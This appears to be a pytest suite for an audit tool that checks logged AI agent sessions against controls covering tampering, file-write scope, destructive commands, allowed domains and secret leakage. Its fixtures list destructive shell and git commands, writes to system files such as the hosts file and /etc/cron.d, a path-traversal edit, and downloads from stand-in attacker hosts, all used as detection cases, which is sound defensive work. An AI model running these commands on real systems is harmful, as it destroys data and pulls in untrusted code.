"""Each control has a passing fixture and an exception fixture, and every
exception must point at the seq numbers of its evidence."""

from __future__ import annotations

import pytest

from agent_ledger.audit import audit_sessions
from agent_ledger.config import Config
from agent_ledger.controls import (EXCEPTION, PASS, domain_allowed, load_controls)
from agent_ledger.store import Ledger

from conftest import bypass_triggers

CWD = "C:\\work\\proj"
SID = "s-test"


class S:
    """Tiny builder for hook-shaped entries in one session."""

    def __init__(self, led: Ledger, sid: str = SID, cwd: str = CWD):
        self.led, self.sid, self.cwd, self.n = led, sid, cwd, 0
        self.hook("SessionStart", source="startup")

    def hook(self, event: str, **f):
        return self.led.append(self.sid, "claude-code", event, "claude",
                               {"session_id": self.sid, "hook_event_name": event, "cwd": self.cwd,
                                "scratchpad_dir": "C:\\tmp\\scratch", **f})

    def tool(self, name, tool_input, outcome="post"):
        """outcome: post | fail | none (no outcome) | orphan (outcome without start)"""
        self.n += 1
        tid = f"toolu_{self.n}"
        seqs = []
        if outcome != "orphan":
            seqs.append(self.hook("PreToolUse", tool_name=name, tool_input=tool_input, tool_use_id=tid).seq)
        if outcome in ("post", "orphan"):
            seqs.append(self.hook("PostToolUse", tool_name=name, tool_input=tool_input, tool_use_id=tid,
                                  tool_response={"ok": True}).seq)
        elif outcome == "fail":
            seqs.append(self.hook("PostToolUseFailure", tool_name=name, tool_input=tool_input, tool_use_id=tid,
                                  error="exit 1").seq)
        return seqs


@pytest.fixture
def controls():
    return load_controls()


def run(led, controls, sid=SID):
    _chain, (a,) = audit_sessions(led, [sid], controls)
    return {r.id: r for r in a.results}


def exc_seqs(result):
    return sorted({s for f in result.exceptions for s in f.seqs})


# --- C1 -----------------------------------------------------------------------

def test_c1_pass(ledger, controls):
    S(ledger).tool("Read", {"file_path": f"{CWD}\\a.py"})
    assert run(ledger, controls)["C1"].result == PASS


def test_c1_exception_points_at_tampered_seq(ledger, controls):
    s = S(ledger)
    seqs = s.tool("Read", {"file_path": f"{CWD}\\a.py"})
    bypass_triggers(ledger.conn)
    ledger.conn.execute("UPDATE entries SET payload_json = '{}' WHERE seq = ?", (seqs[0],))
    r = run(ledger, controls)["C1"]
    assert r.result == EXCEPTION and exc_seqs(r) == [seqs[0]]
    assert "inside this session" in r.note and "triggers missing" in r.note


# --- C2 -----------------------------------------------------------------------

def test_c2_pass_including_recorded_failure(ledger, controls):
    s = S(ledger)
    s.tool("Bash", {"command": "dir"})
    s.tool("Bash", {"command": "exit 1"}, outcome="fail")
    r = run(ledger, controls)["C2"]
    assert r.result == PASS and r.population == 2


def test_c2_exception_missing_outcome_and_orphan(ledger, controls):
    s = S(ledger)
    s.tool("Bash", {"command": "dir"})
    missing = s.tool("Bash", {"command": "long-job"}, outcome="none")
    orphan = s.tool("Read", {"file_path": f"{CWD}\\x"}, outcome="orphan")
    r = run(ledger, controls)["C2"]
    assert r.result == EXCEPTION and exc_seqs(r) == sorted(missing + orphan)
    assert any("no PostToolUse" in f.detail for f in r.exceptions)
    assert any("no PreToolUse" in f.detail for f in r.exceptions)


def test_c2_pairs_by_id_even_if_post_lands_first(ledger, controls):
    """Async hooks can append Post before Pre: pairing is by tool_use_id, not order."""
    s = S(ledger)
    s.hook("PostToolUse", tool_name="Read", tool_input={}, tool_use_id="toolu_x", tool_response={})
    s.hook("PreToolUse", tool_name="Read", tool_input={}, tool_use_id="toolu_x")
    assert run(ledger, controls)["C2"].result == PASS


# --- C3 -----------------------------------------------------------------------

def test_c3_pass_inside_cwd_scratchpad_relative_and_case(ledger, controls):
    s = S(ledger)
    s.tool("Write", {"file_path": f"{CWD}\\src\\a.py"})
    s.tool("Edit", {"file_path": "c:/WORK/proj/src/a.py"})            # case and slashes differ
    s.tool("Write", {"file_path": "docs\\notes.md"})                   # relative to cwd
    s.tool("Write", {"file_path": "C:\\tmp\\scratch\\x.txt"})          # scratchpad
    r = run(ledger, controls)["C3"]
    assert r.result == PASS and r.population == 4


def test_c3_exception_outside_and_traversal(ledger, controls):
    s = S(ledger)
    s.tool("Write", {"file_path": f"{CWD}\\ok.py"})
    out = s.tool("Write", {"file_path": "C:\\Windows\\System32\\drivers\\etc\\hosts"})
    sneaky = s.tool("Edit", {"file_path": f"{CWD}\\..\\proj-other\\x.py"})   # ..\ escape, prefix trick
    r = run(ledger, controls)["C3"]
    assert r.result == EXCEPTION and exc_seqs(r) == sorted(out + sneaky)


def test_c3_posix_paths(tmp_path, controls):
    from conftest import make_cfg
    with Ledger(tmp_path / "p.db", make_cfg(tmp_path)) as led:
        s = S(led, cwd="/home/dev/proj")
        s.tool("Write", {"file_path": "/home/dev/proj/a.py"})
        bad = s.tool("Write", {"file_path": "/etc/cron.d/job"})
        r = run(led, controls)["C3"]
        assert exc_seqs(r) == bad


# --- C4 -----------------------------------------------------------------------

SAFE = ["git status", "rm notes.txt", "Remove-Item .\\out.log", "git push origin main", "dir /b",
        "Get-ChildItem -Recurse -Filter *.py", "python -m pytest -q", "echo format is fine"]
DESTRUCTIVE = [
    "rm -rf build/", "rm -fr ~/x", "sudo rm -r -f /var/tmp/x", "Remove-Item -Recurse -Force C:\\proj\\dist",
    "ri .\\cache -r", "rm -Recurse node_modules", "del /s /q *.tmp", "rmdir /S /Q old", "rd /s build",
    "git push --force origin main", "git push -f", "git push origin +main", "git push --force-with-lease",
    "git reset --hard HEAD~3", "git clean -fdx", "format D: /q", "Format-Volume -DriveLetter E",
    "DROP TABLE users;", "shutdown /s /t 0", "chmod -R 777 /srv",
]


def test_c4_pass(ledger, controls):
    s = S(ledger)
    for cmd in SAFE:
        s.tool("Bash", {"command": cmd})
    r = run(ledger, controls)["C4"]
    assert r.result == PASS, [f.detail for f in r.exceptions]
    assert r.population == len(SAFE)


@pytest.mark.parametrize("cmd", DESTRUCTIVE)
def test_c4_exception(ledger, controls, cmd):
    s = S(ledger)
    s.tool("Bash", {"command": "git status"})
    seqs = s.tool("PowerShell", {"command": cmd})
    r = run(ledger, controls)["C4"]
    assert r.result == EXCEPTION and exc_seqs(r) == seqs


def test_c4_checks_commands_run_in_the_terminal_panel(ledger, controls):
    s = S(ledger)
    s.tool("mcp__terminal__run_in_terminal", {"command": "git status", "cwd": CWD})
    seqs = s.tool("mcp__terminal__run_in_terminal", {"command": "Remove-Item -Recurse -Force .\\dist", "cwd": CWD})
    s.tool("mcp__terminal__read_terminal", {"lines": 50})                  # no command: not counted
    r = run(ledger, controls)["C4"]
    assert r.result == EXCEPTION and r.population == 2 and exc_seqs(r) == seqs


# --- C5 -----------------------------------------------------------------------

def test_domain_matching():
    allowed = ["github.com", "localhost"]
    assert domain_allowed("github.com", allowed) and domain_allowed("api.github.com", allowed)
    assert not domain_allowed("evilgithub.com", allowed) and not domain_allowed("github.com.evil.io", allowed)


def test_c5_pass(ledger, controls):
    s = S(ledger)
    s.tool("WebFetch", {"url": "https://docs.claude.com/x", "prompt": "p"})
    s.tool("Bash", {"command": "curl http://localhost:1234/v1/models"})
    s.tool("mcp__browser__navigate", {"url": "https://raw.githubusercontent.com/a/b/main/README.md"})
    r = run(ledger, controls)["C5"]
    assert r.result == PASS and r.population == 3


def test_c5_exception(ledger, controls):
    s = S(ledger)
    s.tool("WebFetch", {"url": "https://docs.claude.com/x"})
    a = s.tool("WebFetch", {"url": "https://evil.example.com/payload"})
    b = s.tool("PowerShell", {"command": "Invoke-WebRequest -Uri 'https://files.example.net/a.zip' -OutFile a.zip"})
    c = s.tool("mcp__browser__navigate", {"url": "https://github.com.attacker.io/login"})
    d = s.tool("mcp__terminal__run_in_terminal", {"command": "curl -o x.sh https://dl.example.org/x.sh"})
    r = run(ledger, controls)["C5"]
    assert r.result == EXCEPTION and exc_seqs(r) == sorted(a + b + c + d)


# --- C6 -----------------------------------------------------------------------

def test_c6_pass_after_redaction(ledger, controls):
    s = S(ledger)
    s.tool("Bash", {"command": "set API_KEY=" + "abcd" + "efgh5678"})      # redacted at write time
    assert run(ledger, controls)["C6"].result == PASS


def test_c6_exception_when_something_slipped_through(tmp_path, controls):
    """E.g. captured with email redaction off, or before a pattern existed."""
    from conftest import make_cfg
    cfg = make_cfg(tmp_path)
    with Ledger(cfg.db_path, cfg) as led, Ledger(cfg.db_path, cfg._replace(redact_emails=False)) as raw:
        S(led).tool("Read", {"file_path": f"{CWD}\\a"})
        e = raw.append(SID, "claude-code", "PostToolUse", "claude",
                       {"tool_response": {"content": "owner: " + "ops" + "@" + "example.com"}})
        r = run(led, controls)["C6"]
        assert r.result == EXCEPTION and exc_seqs(r) == [e.seq]
        assert "example.com" not in r.exceptions[0].detail      # never echo the secret


# --- wrapper events and reviewer entries -------------------------------------------

def test_wrapper_events_are_tested(ledger, controls):
    led = ledger
    led.append("w", "claim-verifier", "session_start", "system", {"cwd": "C:\\work\\claims"})
    w1 = led.append("w", "claim-verifier", "file_write", "agent", {"path": "C:\\elsewhere\\x.md"})
    w2 = led.append("w", "claim-verifier", "http_request", "agent", {"url": "https://api.unknown.example/x"})
    led.append("w", "claim-verifier", "llm_call", "agent", {"base_url": "http://localhost:1234/v1", "model": "m"})
    w3 = led.append("w", "claim-verifier", "command", "agent", {"command": "rm -rf out"})
    r = run(led, controls, "w")
    assert exc_seqs(r["C3"]) == [w1.seq] and exc_seqs(r["C5"]) == [w2.seq] and exc_seqs(r["C4"]) == [w3.seq]
    assert r["C2"].result == PASS and r["C2"].population == 0


def test_signoff_entries_are_not_agent_activity(ledger, controls):
    s = S(ledger)
    s.tool("Bash", {"command": "dir"})
    ledger.append(SID, "agent-ledger", "signoff", "reviewer:x", {"notes": "rm -rf is fine here", "url": "https://x.example"})
    r = run(ledger, controls)
    assert r["C4"].result == PASS and r["C5"].result == PASS


def test_disabled_control_is_skipped(ledger, tmp_path):
    from agent_ledger.config import ROOT
    text = (ROOT / "controls.toml").read_text(encoding="utf-8").replace(
        '[C6]\nname = "Secrets"', '[C6]\nenabled = false\nname = "Secrets"', 1)
    text = text.replace('objective = "No stored payload still contains a secret-shaped value after redaction."\nenabled = true',
                        'objective = "x"')
    f = tmp_path / "controls.toml"
    f.write_text(text, encoding="utf-8")
    S(ledger).tool("Bash", {"command": "dir"})
    assert "C6" not in run(ledger, load_controls(f))


def test_bad_regex_is_reported(tmp_path):
    f = tmp_path / "c.toml"
    f.write_text('[C4]\nname="x"\n[[C4.patterns]]\nlabel="broken"\nregex="(unclosed"\n', encoding="utf-8")
    with pytest.raises(ValueError, match="broken"):
        load_controls(f)



def test_c5_drops_punctuation_after_a_url_in_a_command(ledger, controls):
    s = S(ledger)
    s.tool("Bash", {"command": "echo see http://ts.example.org; curl https://docs.claude.com/x."})
    r = run(ledger, controls)["C5"]
    assert [f.detail for f in r.exceptions] == [
        "Bash command: ts.example.org is not on the allowlist (http://ts.example.org)"]
